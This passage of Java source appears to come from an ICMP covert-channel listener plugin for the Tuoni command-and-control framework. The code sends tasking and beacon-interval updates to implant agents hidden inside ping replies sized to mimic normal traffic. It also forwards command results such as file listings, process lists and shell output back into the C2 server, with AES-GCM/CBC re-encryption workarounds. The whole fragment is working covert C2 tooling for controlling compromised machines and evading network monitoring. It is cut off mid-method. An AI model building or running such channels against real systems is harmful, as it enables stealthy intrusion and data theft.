                    ByteBuffer keyBuf = meta.aesKey().duplicate();
                    keyBuf.rewind();
                    savedKeyBytes = new byte[keyBuf.remaining()];
                    keyBuf.get(savedKeyBytes);
                    savedAlg = session.isGcmAgent()
                        ? com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_GCM
                        : com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC;
                }
                AgentMetadata updated = meta.toBuilder().workingDir(cdProp).build();
                var future = agent.submitSerializedRequest(updated, ByteBuffer.allocate(0));
                if (future != null) {
                    try { future.get(5, java.util.concurrent.TimeUnit.SECONDS); }
                    catch (Exception ignored) {}
                }
                if (savedKeyBytes != null) {
                    restoreGcmKey(session, savedKeyBytes, savedAlg, meta);
                }
                log.info("Updated workingDir for {} to: {}", session.getAgentGuid(), cdProp);
            } catch (Exception e) {
                log.warn("Failed to update workingDir for {}: {}", session.getAgentGuid(), e.getMessage());
            }
        }
        int[] beaconUpdate = session.pollPendingBeaconUpdate();
        if (beaconUpdate != null) {
            byte[] payload = ByteBuffer.allocate(8).order(ByteOrder.LITTLE_ENDIAN)
                .putInt(beaconUpdate[0]).putInt(beaconUpdate[1]).array();
            byte[] response = session.encodePacket(IcmpCovertPacket.MSG_CONFIG_UPDATE,
                IcmpCovertPacket.FLAG_SINGLE, (short) 0, payload,
                requestDataLen, osDefault);
            sendReply.accept(response);
            log.info("Sent CONFIG_UPDATE to {}: beacon={}ms-{}ms", session.getSessionKey(), beaconUpdate[0], beaconUpdate[1]);
            return;
        }

        /* Priority 1: Send pending outbound fragments */
        if (session.hasOutboundFragments()) {
            byte[] stored = session.pollOutboundFragment();
            if (stored != null) {
                IcmpSession.OutboundFragment frag = session.deserializeFragment(stored);
                log.debug("Delivering fragment to {} ({} bytes, flags=0x{})",
                    session.getSessionKey(), frag.payload().length,
                    Integer.toHexString(frag.flags()));
                byte[] response = session.encodePacket(IcmpCovertPacket.MSG_TASKING,
                    frag.flags(), (short) 0, frag.payload(),
                    requestDataLen, osDefault);
                sendReply.accept(response);
                return;
            }
        }

        /* Priority 2: Dequeue next pending command */
        byte[] pendingCommand = session.dequeuePendingCommand();
        if (pendingCommand != null) {
            log.info("Delivering tasking to {} ({} bytes, first4={})", session.getSessionKey(), pendingCommand.length,
                bytesToHex(pendingCommand.length > 4 ? Arrays.copyOf(pendingCommand, 4) : pendingCommand));
            IcmpSession.OutboundFragment firstFrag = session.fragmentCommand(pendingCommand);
            byte[] response = session.encodePacket(IcmpCovertPacket.MSG_TASKING,
                firstFrag.flags(), (short) 0, firstFrag.payload(),
                requestDataLen, osDefault);
            sendReply.accept(response);
            return;
        }

        /* No C2 data — send encrypted ACK padded to match request size.
         * PacketCodec.encode handles reply-size mimicry (same length as request). */
        byte[] ack = session.encodePacket(IcmpCovertPacket.MSG_ACK,
            IcmpCovertPacket.FLAG_SINGLE, (short) 0, null,
            requestDataLen, osDefault);
        sendReply.accept(ack);
    }

    private void handleResult(IcmpSession session, IcmpCovertPacket packet,
                              Consumer<byte[]> sendReply, int requestDataLen) {
        if (session.getAgent() == null) {
            log.warn("Result from {} but no agent object", session.getSessionKey());
            return;
        }

        try {
            byte[] resultData = packet.payload();
            if (resultData == null || resultData.length == 0) {
                log.warn("Result payload empty from {}", session.getSessionKey());
                return;
            }
            log.debug("Result from {}: {} bytes", session.getSessionKey(), resultData.length);

            AgentMetadata currentMeta = session.getAgent().getLatestAgentMetadata();

            /*
             * Three-way result routing based on agent type:
             *
             * 1. GCM agents (DEF/.NET): nonce=12 bytes.
             *    submitSerializedRequest has a Tuoni SDK bug — it always re-registers
             *    the key as AES128_CBC, corrupting GCM agents. Workaround: decrypt GCM,
             *    re-encrypt as CBC, submit, then restore the GCM key.
             *
             * 2. Mac/custom agents (no agent-level encryption): parts=null.
             *    Results arrive as plaintext TLV. Wrap in a CBC envelope using the
             *    listener-generated key and submit via the CBC bridge.
             *
             * 3. COM agents (own CBC key): nonce=16 bytes, agentOwnsKey=true.
             *    Results are already encrypted in the format Tuoni expects.
             *    Pass through to submitSerializedRequest as-is — Tuoni decrypts
             *    using the agent's own key.
             */
            SerializedRequestParts parts = parseSerializedRequestTlv(resultData);
            if (parts != null && parts.nonceLen == 12 && currentMeta != null
                    && currentMeta.aesKey() != null && currentMeta.aesKey().hasRemaining()) {
                /* GCM agent — hybrid approach: decrypt GCM, re-encrypt as CBC,
                 * submit via submitSerializedRequest (handles ALL result types
                 * including structured ls/ps), then restore GCM key immediately */
                handleResultGcmHybrid(session, resultData, parts, currentMeta);
            } else if (parts == null && !session.isGcmAgent()) {
                /* Non-GCM agent sending raw plaintext results (Mac agent) — CBC bridge */
                handleResultUnencrypted(session, resultData, currentMeta);
            } else if (parts != null && parts.nonceLen == 16 && session.isAgentOwnsKey()) {
                /* COM agent with own CBC key — result is already in the format
                 * Tuoni expects (encrypted with the agent's own key). Just pass
                 * it through to submitSerializedRequest for Tuoni to decrypt. */
                log.info("COM result passthrough: {} bytes for {} (nonce={})",
                    resultData.length, session.getAgentGuid(), parts.nonceLen);
                var future = session.getAgent().submitSerializedRequest(
                    currentMeta, ByteBuffer.wrap(resultData));
                if (future != null) {
                    try {
                        future.get(10, java.util.concurrent.TimeUnit.SECONDS);
                        log.info("COM result submitted for {}", session.getAgentGuid());
                    } catch (Exception ex) {
                        log.warn("COM submitSerializedRequest failed for {}: {}",
                            session.getAgentGuid(), ex.getMessage());
                    }
                }
            } else {
                /* Fallback — passthrough as-is */
                var future = session.getAgent().submitSerializedRequest(
                    currentMeta, ByteBuffer.wrap(resultData));
                if (future != null) {
                    future.whenComplete((v, err) -> {
                        if (err != null) {
                            log.warn("submitSerializedRequest failed for {}: {}",
                                session.getSessionKey(), err.getMessage());
                        } else {
                            log.info("Result submitted successfully for {}", session.getSessionKey());
                        }
                    });
                }
            }
        } catch (Exception e) {
            log.error("Error handling result from {}", session.getSessionKey(), e);
        }

        int osDefault = getOsDefaultSize(session);
        byte[] ack = session.encodePacket(IcmpCovertPacket.MSG_ACK,
                                           IcmpCovertPacket.FLAG_SINGLE, (short) 0, null,
                                           requestDataLen, osDefault);
        sendReply.accept(ack);
    }

    /**
     * Intercept native command results and reformat the raw text buffer
     * into the structured TLV that Tuoni's native result parser expects.
     * The resultData may contain multiple concatenated 0x84 result TLVs.
     */
    private byte[] maybeWrapNativeResult(byte[] resultData, IcmpSession session) {
        if (resultData == null || resultData.length < 10) return resultData;

        java.io.ByteArrayOutputStream out = null;
        int offset = 0;

        while (offset + 5 <= resultData.length) {
            int rootType = resultData[offset] & 0xFF;
            if (rootType != 0x84) break;
            int rootLen = ByteBuffer.wrap(resultData, offset + 1, 4)
                .order(ByteOrder.LITTLE_ENDIAN).getInt();
            if (rootLen < 0 || offset + 5 + rootLen > resultData.length) break;

            int entryStart = offset;
            int entryLen = 5 + rootLen;

            /* Parse children to find cmd_id and buffer */
            int cOff = offset + 5;
            int cEnd = offset + entryLen;
            int cmdId = -1;
            byte[] buffer = null;
            boolean success = true;
            String errorMsg = null;

            while (cOff + 5 <= cEnd) {
                int cType = resultData[cOff] & 0xFF;
                int cLen = ByteBuffer.wrap(resultData, cOff + 1, 4)
                    .order(ByteOrder.LITTLE_ENDIAN).getInt();
                cOff += 5;
                if (cLen < 0 || cOff + cLen > cEnd) break;

                if (cType == 0x01 && cLen >= 4) {
                    cmdId = ByteBuffer.wrap(resultData, cOff, 4)
                        .order(ByteOrder.LITTLE_ENDIAN).getInt();
                } else if (cType == 0x02) {
                    buffer = Arrays.copyOfRange(resultData, cOff, cOff + cLen);
                } else if (cType == 0x03 && cLen >= 1) {
                    success = (resultData[cOff] & 0xFF) != 0;
                } else if (cType == 0x04 && cLen > 0) {
                    errorMsg = new String(resultData, cOff, cLen).trim();
                }
                cOff += cLen;
            }

            Integer typeCode = cmdId >= 0 ? nativeCommandIds.get(cmdId) : null;
            if (typeCode != null && buffer != null && buffer.length > 0) {
                nativeCommandIds.remove(cmdId);
                ParsedResult pr = new ParsedResult();
                pr.commandId = cmdId;
                pr.success = success;
                pr.data = buffer;
                pr.errorMsg = errorMsg;
                ByteBuffer wrapped = wrapNativeResult(typeCode, pr, session);
                byte[] newEntry = rebuildServerResultTlv(cmdId,
                    wrapped != null ? wrapped.array() : buffer, success, errorMsg);
                log.info("Wrapped native result: cmd={} typeCode={} rawLen={} wrappedLen={}",
                    cmdId, typeCode, buffer.length, newEntry.length);

                if (out == null) {
                    out = new java.io.ByteArrayOutputStream(resultData.length + 1024);
                    if (entryStart > 0)
                        out.write(resultData, 0, entryStart);
                }
                out.write(newEntry, 0, newEntry.length);
            } else if (out != null) {
                out.write(resultData, entryStart, entryLen);
            }

            offset += entryLen;
        }

        if (out != null) {
            if (offset < resultData.length)
                out.write(resultData, offset, resultData.length - offset);
            return out.toByteArray();
        }
        return resultData;
    }

    /**
     * Handle results from unencrypted agents (Mac/custom, agentOwnsKey=false).
     * These agents send raw plaintext 0x84 (SRV_RESULT_ROOT) TLVs.
     *
     * The listener generates a synthetic CBC key at registration and uses it here
     * to wrap plaintext results into an encrypted 0x93 TLV that Tuoni can process
     * via submitSerializedRequest. Also calls maybeWrapNativeResult() to reformat
     * raw text output into the structured TLV format Tuoni expects for native
     * commands (ls, ps, exec).
     */
    private void handleResultUnencrypted(IcmpSession session, byte[] resultData,
                                          AgentMetadata currentMeta) {
        if (resultData == null || resultData.length == 0) return;

        /* Intercept native command results — reformat raw text to structured TLV */
        resultData = maybeWrapNativeResult(resultData, session);

        try {
            byte[] sessionKey = session.getTuoniAesKey();
            if (sessionKey == null) {
                log.warn("No CBC key on session {} — using fallback", session.getAgentGuid());
                handleResultUnencryptedFallback(session, resultData, currentMeta);
                return;
            }

            byte[] cbcIv = new byte[16];
            new java.security.SecureRandom().nextBytes(cbcIv);

            AgentMetadata cbcMeta = currentMeta.toBuilder()
                .aesKey(ByteBuffer.wrap(sessionKey))
                .encryptionAlgorithm(com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC)
                .build();

            javax.crypto.Cipher cbcCipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
            cbcCipher.init(javax.crypto.Cipher.ENCRYPT_MODE,
                new javax.crypto.spec.SecretKeySpec(sessionKey, "AES"),
                new javax.crypto.spec.IvParameterSpec(cbcIv));
            byte[] cbcCiphertext = cbcCipher.doFinal(resultData);

            byte[] cbcTlv = buildCbcSerializedRequestTlv((byte) 1, cbcIv, cbcCiphertext);

            var future = session.getAgent().submitSerializedRequest(cbcMeta, ByteBuffer.wrap(cbcTlv));
            boolean submitOk = false;
            if (future != null) {
                try {
                    future.get(10, java.util.concurrent.TimeUnit.SECONDS);
                    submitOk = true;
                    log.info("Unencrypted result submitted via CBC bridge for {} ({} bytes plaintext)",
                        session.getAgentGuid(), resultData.length);
                } catch (Exception ex) {
                    log.warn("submitSerializedRequest (CBC bridge) failed for {}: {}",
                        session.getAgentGuid(), ex.getMessage());
                }
            }

            if (!submitOk) {
                handleResultUnencryptedFallback(session, resultData, currentMeta);
            }
        } catch (Exception e) {
            log.error("CBC bridge failed for {}, trying fallback", session.getAgentGuid(), e);
            handleResultUnencryptedFallback(session, resultData, currentMeta);
        }
    }

    /**
     * Fallback for Mac/custom agent results when the CBC-wrap approach in
     * handleResultUnencrypted fails. Uses submitAgentResult directly --
     * works for text results only, not structured (ls, ps).
     */
    private void handleResultUnencryptedFallback(IcmpSession session, byte[] resultData,
                                                  AgentMetadata currentMeta) {
        int offset = 0;
        int submitted = 0;
        while (offset + 5 <= resultData.length) {
            int typeByte = resultData[offset] & 0xFF;
            boolean isParent = (typeByte & 0x80) != 0;
            int type = typeByte & 0x7F;

            int len = ByteBuffer.wrap(resultData, offset + 1, 4)
                .order(ByteOrder.LITTLE_ENDIAN).getInt();
            int entryLen = 5 + len;
            if (offset + entryLen > resultData.length) break;

            if (type == 0x04 && isParent) {
                int commandId = 0;
                byte[] data = null;
                byte statusByte = 2;
                String errorMsg = null;

                int inner = offset + 5;
                int innerEnd = offset + entryLen;
                while (inner + 5 <= innerEnd) {
                    int cType = resultData[inner] & 0x7F;
                    boolean cParent = (resultData[inner] & 0x80) != 0;
                    int cLen = ByteBuffer.wrap(resultData, inner + 1, 4)
                        .order(ByteOrder.LITTLE_ENDIAN).getInt();
                    inner += 5;
                    if (inner + cLen > innerEnd) break;

                    if (!cParent) {
                        switch (cType) {
                            case 0x01:
                                if (cLen >= 4)
                                    commandId = ByteBuffer.wrap(resultData, inner, 4)
                                        .order(ByteOrder.LITTLE_ENDIAN).getInt();
                                break;
                            case 0x02:
                                data = new byte[cLen];
                                System.arraycopy(resultData, inner, data, 0, cLen);
                                break;
                            case 0x03:
                                if (cLen >= 1) statusByte = resultData[inner];
                                break;
                            case 0x04:
                                errorMsg = new String(resultData, inner, cLen,
                                    java.nio.charset.StandardCharsets.UTF_8);
                                break;
                        }
                    } else if (cType == 0x02) {
                        data = new byte[cLen];
                        System.arraycopy(resultData, inner, data, 0, cLen);
                    }
                    inner += cLen;
                }

                if (commandId > 0) {
                    AgentResult.ResultStatus status = switch (statusByte) {
                        case 0 -> AgentResult.ResultStatus.FAILED;
                        case 1 -> AgentResult.ResultStatus.ONGOING;
                        default -> AgentResult.ResultStatus.SUCCESS;
                    };
                    try {
                        session.getAgent().submitAgentResult(currentMeta, new AgentResult(
                            commandId,
                            ByteBuffer.wrap(data != null ? data : new byte[0]),
                            status, errorMsg));
                        submitted++;
                        log.info("Fallback result submitted: cmd={} status={} dataLen={}",
                            commandId, status, data != null ? data.length : 0);
                    } catch (Exception e) {
                        log.warn("submitAgentResult fallback failed for cmd={}: {}", commandId, e.getMessage());
                    }
                }
            }
            offset += entryLen;
        }
        if (submitted == 0 && resultData.length > 0) {
            log.warn("No valid 0x84 result TLVs found in {} bytes from {}",
                resultData.length, session.getSessionKey());
        }
    }

    /**
     * Parts extracted from Tuoni's serialized request TLV (0x93 container).
     * Format: 0x93 [len] { 0x01:[1 byte], 0x04:[nonce], 0x10:[ciphertext] }
     */
    private record SerializedRequestParts(
        byte isRequest,
        byte[] nonce,
        int nonceLen,
        byte[] ciphertext,
        int ciphertextLen,
        /* Offsets for rebuilding the TLV */
        int nonceChildOffset,   // offset of 0x04 type byte in original
        int cipherChildOffset   // offset of 0x10 type byte in original
    ) {}

    /**
     * Parse Tuoni's serialized request/response TLV (0x93 outer container).
     * Returns null if the data doesn't match the expected format.
     */
    private SerializedRequestParts parseSerializedRequestTlv(byte[] data) {
        if (data == null || data.length < 10) return null;

        int offset = 0;
        int rootType = data[offset] & 0xFF;
        if (rootType != 0x93) return null; // not a serialized request TLV
        offset++;

        int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
        offset += 4;

        byte isRequest = 0;
        byte[] nonce = null;
        int nonceLen = 0;
        byte[] ciphertext = null;
        int ciphertextLen = 0;
        int nonceChildOffset = -1;
        int cipherChildOffset = -1;

        while (offset + 5 <= data.length) {
            int type = data[offset] & 0xFF;
            int childOffset = offset;
            offset++;
            if (offset + 4 > data.length) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;

            switch (type) {
                case 0x01:
                    if (len >= 1) isRequest = data[offset];
                    break;
                case 0x04:
                    nonceLen = len;
                    nonce = new byte[len];
                    System.arraycopy(data, offset, nonce, 0, len);
                    nonceChildOffset = childOffset;
                    break;
                case 0x10:
                    ciphertextLen = len;
                    ciphertext = new byte[len];
                    System.arraycopy(data, offset, ciphertext, 0, len);
                    cipherChildOffset = childOffset;
                    break;
            }
            offset += len;
        }

        if (nonce == null || ciphertext == null) return null;
        return new SerializedRequestParts(isRequest, nonce, nonceLen,
            ciphertext, ciphertextLen, nonceChildOffset, cipherChildOffset);
    }

    /**
     * Hybrid GCM result handler: decrypt GCM → re-encrypt CBC → submitSerializedRequest → restore GCM key.
     *
     * submitSerializedRequest has a Tuoni SDK bug: it always re-registers the agent's
     * symmetric key as AES128_CBC. For GCM agents (DEF/.NET) this corrupts the key.
     * However, submitSerializedRequest is the ONLY path that correctly commits ALL
     * result types — submitAgentResult works for text results (whoami, cmd, powershell)
     * but structured results (ls, ps) get "Result were not committed" and are discarded.
     *
     * Hybrid strategy:
     *   1. Decrypt the GCM ciphertext with the agent's real AES key
     *   2. Re-encrypt the plaintext as AES-128-CBC with a random IV
     *   3. Build a new 0x93 TLV with the CBC ciphertext (16-byte IV signals CBC)
     *   4. Submit via submitSerializedRequest (processes and commits all result types)
     *   5. Immediately restore the GCM key via registerAgent with original metadata
     *
     * The window between key corruption (step 4) and restoration (step 5) is minimal
     * since we block on the future synchronously.
     */
    private void handleResultGcmHybrid(IcmpSession session, byte[] originalData,
                                        SerializedRequestParts parts,
                                        AgentMetadata originalMeta) {
        try {
            /* Clone the AES key bytes before anything consumes the ByteBuffer.
             * ByteBuffer is positional — duplicate + rewind gives us a clean view. */
            ByteBuffer keyBuf = originalMeta.aesKey().duplicate();
            keyBuf.rewind();
            byte[] savedKeyBytes = new byte[keyBuf.remaining()];
            keyBuf.get(savedKeyBytes);
            /* Force GCM — we KNOW this is a GCM agent (nonce=12 bytes). The metadata
             * may already show CBC from prior submitSerializedRequest corruption,
             * so we cannot trust originalMeta.encryptionAlgorithm(). */
            com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm savedAlgorithm =
                com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_GCM;

            log.debug("GCM hybrid result from {}: {} bytes, {}-byte nonce",
                session.getSessionKey(), parts.ciphertextLen, parts.nonceLen);

            /* Step 1: Decrypt with AES-128-GCM */
            javax.crypto.spec.SecretKeySpec keySpec = new javax.crypto.spec.SecretKeySpec(savedKeyBytes, "AES");
            javax.crypto.Cipher gcmCipher = javax.crypto.Cipher.getInstance("AES/GCM/NoPadding");
            javax.crypto.spec.GCMParameterSpec gcmSpec =
                new javax.crypto.spec.GCMParameterSpec(128, parts.nonce);
            gcmCipher.init(javax.crypto.Cipher.DECRYPT_MODE, keySpec, gcmSpec);
            byte[] plaintext = gcmCipher.doFinal(parts.ciphertext);

            log.debug("GCM decrypt OK: {} bytes plaintext", plaintext.length);

            /* Step 2: Re-encrypt with AES-128-CBC */
            byte[] cbcIv = new byte[16];
            new java.security.SecureRandom().nextBytes(cbcIv);
            javax.crypto.Cipher cbcCipher = javax.crypto.Cipher.getInstance("AES/CBC/PKCS5Padding");
            javax.crypto.spec.IvParameterSpec ivSpec = new javax.crypto.spec.IvParameterSpec(cbcIv);
            cbcCipher.init(javax.crypto.Cipher.ENCRYPT_MODE, keySpec, ivSpec);
            byte[] cbcCiphertext = cbcCipher.doFinal(plaintext);

            byte[] cbcTlv = buildCbcSerializedRequestTlv(parts.isRequest, cbcIv, cbcCiphertext);

            /* Step 4: Submit via submitSerializedRequest — handles ALL result types */
            var future = session.getAgent().submitSerializedRequest(
                originalMeta, ByteBuffer.wrap(cbcTlv));

            boolean submitOk = false;
            if (future != null) {
                try {
                    future.get(10, java.util.concurrent.TimeUnit.SECONDS);
                    log.debug("GCM hybrid submit OK for {}", session.getSessionKey());
                    submitOk = true;
                } catch (Exception ex) {
                    log.warn("submitSerializedRequest (GCM hybrid) failed for {}: {}",
                        session.getSessionKey(), ex.getMessage());
                }
            }

            /* Step 5: Restore GCM key — submitSerializedRequest corrupted it to CBC.
             * Rebuild the original metadata and re-register the agent. */
            restoreGcmKey(session, savedKeyBytes, savedAlgorithm, originalMeta);

            if (!submitOk) {
                log.info("Falling back to submitAgentResult for {}", session.getSessionKey());
                /* Fallback: use the direct method for text results at least */
                InnerResultParsed inner = parseInnerResultTlv(plaintext);
                if (inner != null && inner.commandId > 0) {
                    AgentMetadata freshMeta = session.getAgent().getLatestAgentMetadata();
                    session.getAgent().submitAgentResult(freshMeta, new AgentResult(
                        inner.commandId,
                        ByteBuffer.wrap(inner.data != null ? inner.data : new byte[0]),
                        inner.success ? AgentResult.ResultStatus.SUCCESS : AgentResult.ResultStatus.FAILED,
                        inner.errorMsg));
                    log.info("Fallback submitAgentResult OK for cmd={}", inner.commandId);
                }
            }

        } catch (Exception e) {
            log.error("GCM hybrid result handling failed for {}", session.getSessionKey(), e);
        }
    }

    /**
     * Build a Tuoni serialized request TLV (0x93) with CBC-encrypted data.
     * Format: 0x93 [LE len] { 0x01:[1 byte isRequest], 0x04:[16-byte IV], 0x10:[ciphertext] }
     */
    private byte[] buildCbcSerializedRequestTlv(byte isRequest, byte[] iv, byte[] ciphertext) {
        int child1Len = 1 + 4 + 1;                  // 0x01: type(1) + len(4) + data(1)
        int child2Len = 1 + 4 + iv.length;           // 0x04: type(1) + len(4) + IV
        int child3Len = 1 + 4 + ciphertext.length;   // 0x10: type(1) + len(4) + ciphertext
        int totalChildrenLen = child1Len + child2Len + child3Len;

        byte[] tlv = new byte[1 + 4 + totalChildrenLen]; // root: type(1) + len(4) + children
        int offset = 0;

        /* Root: 0x93 */
        tlv[offset++] = (byte) 0x93;
        ByteBuffer.wrap(tlv, offset, 4).order(ByteOrder.LITTLE_ENDIAN).putInt(totalChildrenLen);
        offset += 4;

        /* Child 0x01: isRequest (1 byte) */
        tlv[offset++] = 0x01;
        ByteBuffer.wrap(tlv, offset, 4).order(ByteOrder.LITTLE_ENDIAN).putInt(1);
        offset += 4;
        tlv[offset++] = isRequest;

        /* Child 0x04: IV (16 bytes for CBC) */
        tlv[offset++] = 0x04;
        ByteBuffer.wrap(tlv, offset, 4).order(ByteOrder.LITTLE_ENDIAN).putInt(iv.length);
        offset += 4;
        System.arraycopy(iv, 0, tlv, offset, iv.length);
        offset += iv.length;

        /* Child 0x10: ciphertext */
        tlv[offset++] = 0x10;
        ByteBuffer.wrap(tlv, offset, 4).order(ByteOrder.LITTLE_ENDIAN).putInt(ciphertext.length);
        offset += 4;
        System.arraycopy(ciphertext, 0, tlv, offset, ciphertext.length);

        return tlv;
    }

    /**
     * Attempt to restore the agent's GCM encryption key after submitSerializedRequest
     * corrupted it to CBC. Best-effort only — the real fix is in subscribeToCommands
     * where outbound commands are re-encrypted CBC→GCM before delivery to the agent.
     */
    /**
     * Update the server-side sleep metadata so the GUI timer reflects the new interval.
     * Uses the same submitSerializedRequest pattern as CD updates.
     */
    private void updateSleepMetadata(IcmpSession session, int sleepMs, int sleepRandomMs) {
        try {
            Agent agent = session.getAgent();
            if (agent == null) return;
            AgentMetadata meta = agent.getLatestAgentMetadata();
            if (meta == null) return;

            java.time.Duration sleepDuration = java.time.Duration.ofMillis(sleepMs);
            java.time.Duration sleepRandomDuration = java.time.Duration.ofMillis(sleepRandomMs);

            AgentMetadata updated = meta.toBuilder()
                .sleep(sleepDuration)
                .sleepRandom(sleepRandomDuration)
                .build();
            var future = agent.submitSerializedRequest(updated, ByteBuffer.allocate(0));
            if (future != null) {
                try { future.get(5, java.util.concurrent.TimeUnit.SECONDS); }
                catch (Exception ignored) {}
            }

            /* submitSerializedRequest may clobber GCM keys — restore if needed */
            byte[] savedKeyBytes = null;
            com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm savedAlg = null;
            if (meta.aesKey() != null && meta.aesKey().hasRemaining()) {
                ByteBuffer keyBuf = meta.aesKey().duplicate();
                keyBuf.rewind();
                savedKeyBytes = new byte[keyBuf.remaining()];
                keyBuf.get(savedKeyBytes);
                savedAlg = session.isGcmAgent()
                    ? com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_GCM
                    : com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm.AES128_CBC;
            }
            if (savedKeyBytes != null) {
                restoreGcmKey(session, savedKeyBytes, savedAlg, meta);
            }
            log.info("Updated sleep metadata for {}: sleep={}ms sleepRandom={}ms",
                session.getAgentGuid(), sleepMs, sleepRandomMs);
        } catch (Exception e) {
            log.warn("Failed to update sleep metadata for {}: {}", session.getAgentGuid(), e.getMessage());
        }
    }

    private void restoreGcmKey(IcmpSession session, byte[] savedKeyBytes,
                                com.shelldot.tuoni.plugin.sdk.common.EncryptionAlgorithm savedAlgorithm,
                                AgentMetadata originalMeta) {
        try {
            UUID agentGuid = UUID.fromString(session.getAgentGuid());
            AgentMetadata gcmMeta = originalMeta.toBuilder()
                .aesKey(ByteBuffer.wrap(savedKeyBytes))
                .encryptionAlgorithm(savedAlgorithm)
                .build();
            listenerContext.registerAgent(agentGuid, gcmMeta);
            log.debug("GCM key restored via registerAgent for {} (algorithm={})",
                session.getSessionKey(), savedAlgorithm);
        } catch (Exception e) {
            log.info("registerAgent key restore skipped for {} ({}), CBC→GCM command re-encryption active",
                session.getSessionKey(), e.getMessage());
        }
    }

    /**
     * Parsed fields from Tuoni's inner (decrypted) result TLV.
     */
    private static class MacResultParsed {
        int commandId;
        byte statusByte;
        byte[] data;
        String errorMsg;
    }

    /**
     * Parse the Mac agent's result TLV format.
     * Parent 0xA0 (type 0x20 = RESULT_ROOT) with children:
     *   0x41: RESULT_CMD_ID (uint32)
     *   0x42: RESULT_STATUS (byte — 0x01=SUCCESS, 0x02=ERROR, 0x03=ONGOING)
     *   0x43: RESULT_DATA (bytes)
     *   0x44: RESULT_ERROR (string, optional)
     */
    private MacResultParsed parseMacResultTlv(byte[] data) {
        if (data == null || data.length < 5) return null;

        MacResultParsed result = new MacResultParsed();
        int offset = 0;

        int rootByte = data[offset] & 0xFF;
        boolean isParent = (rootByte & 0x80) != 0;
        int rootType = rootByte & 0x7F;

        if (isParent) {
            offset++;
            if (offset + 4 > data.length) return null;
            int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            int end = offset + rootLen;
            if (end > data.length) end = data.length;

            while (offset + 5 <= end) {
                int childByte = data[offset] & 0xFF;
                boolean childIsParent = (childByte & 0x80) != 0;
                int childType = childByte & 0x7F;
                offset++;
                int childLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
                offset += 4;
                if (childLen < 0 || offset + childLen > end) break;

                if (childIsParent) {
                    offset += childLen;
                    continue;
                }

                switch (childType) {
                    case 0x41: /* RESULT_CMD_ID */
                        if (childLen >= 4) {
                            result.commandId = ByteBuffer.wrap(data, offset, 4)
                                .order(ByteOrder.LITTLE_ENDIAN).getInt();
                        }
                        break;
                    case 0x42: /* RESULT_STATUS */
                        if (childLen >= 1) {
                            result.statusByte = data[offset];
                        }
                        break;
                    case 0x43: /* RESULT_DATA */
                        result.data = new byte[childLen];
                        System.arraycopy(data, offset, result.data, 0, childLen);
                        break;
                    case 0x44: /* RESULT_ERROR */
                        result.errorMsg = new String(data, offset, childLen).trim();
                        break;
                }
                offset += childLen;
            }
        }

        if (result.commandId <= 0) return null;
        return result;
    }

    private static class InnerResultParsed {
        int commandId;
        boolean success = true;
        byte[] data;
        String errorMsg;
    }

    /**
     * Parse the decrypted inner result from Tuoni's agent.
     * The format varies by agent type, but the common structure is:
     *
     * For native commands, the inner plaintext is a TLV tree:
     *   Root 0x93 (parent) {
     *     0x01: [4 bytes LE] command_id
     *     0x02: result payload (raw bytes — stdout, TLV, etc.)
     *   }
     *
     * Returns null if the data cannot be parsed.
     */
    private InnerResultParsed parseInnerResultTlv(byte[] data) {
        if (data == null || data.length < 5) return null;

        InnerResultParsed result = new InnerResultParsed();
        int offset = 0;

        /* Check for parent TLV root (0x93 = 0x80 | 0x13) */
        int rootType = data[offset] & 0xFF;
        if ((rootType & 0x80) != 0) {
            /* Parent TLV — skip root header */
            offset++; // type
            if (offset + 4 > data.length) return null;
            int rootLen = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
        }
        /* else: flat data, try to parse as children directly */

        /* Parse TLV children */
        while (offset + 5 <= data.length) {
            int type = data[offset] & 0xFF;
            offset++;
            if (offset + 4 > data.length) break;
            int len = ByteBuffer.wrap(data, offset, 4).order(ByteOrder.LITTLE_ENDIAN).getInt();
            offset += 4;
            if (len < 0 || offset + len > data.length) break;

            if ((type & 0x80) != 0) {
                /* Parent type — recurse into children */
                int childType = type & 0x7F;
                /* For now, just skip parent nodes and read their children inline */
                continue; /* children follow immediately */
            }

            switch (type) {
                case 0x01: /* command_id */
                    if (len >= 4) {
                        result.commandId = ByteBuffer.wrap(data, offset, 4)
                            .order(ByteOrder.LITTLE_ENDIAN).getInt();
                    } else if (len >= 2) {
                        result.commandId = ByteBuffer.wrap(data, offset, 2)
                            .order(ByteOrder.LITTLE_ENDIAN).getShort() & 0xFFFF;
                    }
                    break;
                case 0x02: /* result data / payload */
                    result.data = new byte[len];
                    System.arraycopy(data, offset, result.data, 0, len);
                    break;
                case 0x03: /* status (1=success, 0=failure) */
                    if (len >= 1) {
                        result.success = (data[offset] & 0xFF) != 0;
                    }
                    break;
                case 0x04: /* error message */
                    result.errorMsg = new String(data, offset, len).trim();
                    break;
            }
            offset += len;
        }

        return result;
    }

    /**
     * Wrap raw agent output in Tuoni's native result serialization format.
     *
     * Tuoni native commands (shelldot.commands.native:*) expect results in the
     * same TLV format that Tuoni's own agents use. Observed format:
     *
     * Each native command type has its own expected result format:
     * - sh/cmd/run (7,8,9): raw UTF-8 text bytes (no TLV)
     * - cd (14): ignored by parser, just needs any buffer
     * - sleep (5), die (6): empty buffer
     * - ls (4): Tuoni structured TLV with directory/file entries
     * - ps (11): Tuoni structured TLV with process entries
     */
    private ByteBuffer wrapNativeResult(int typeCode, ParsedResult parsed, IcmpSession session) {
        byte[] stdout = parsed.data != null ? parsed.data : new byte[0];
        boolean isWindows = isWindowsAgent(session);

        return switch (typeCode) {
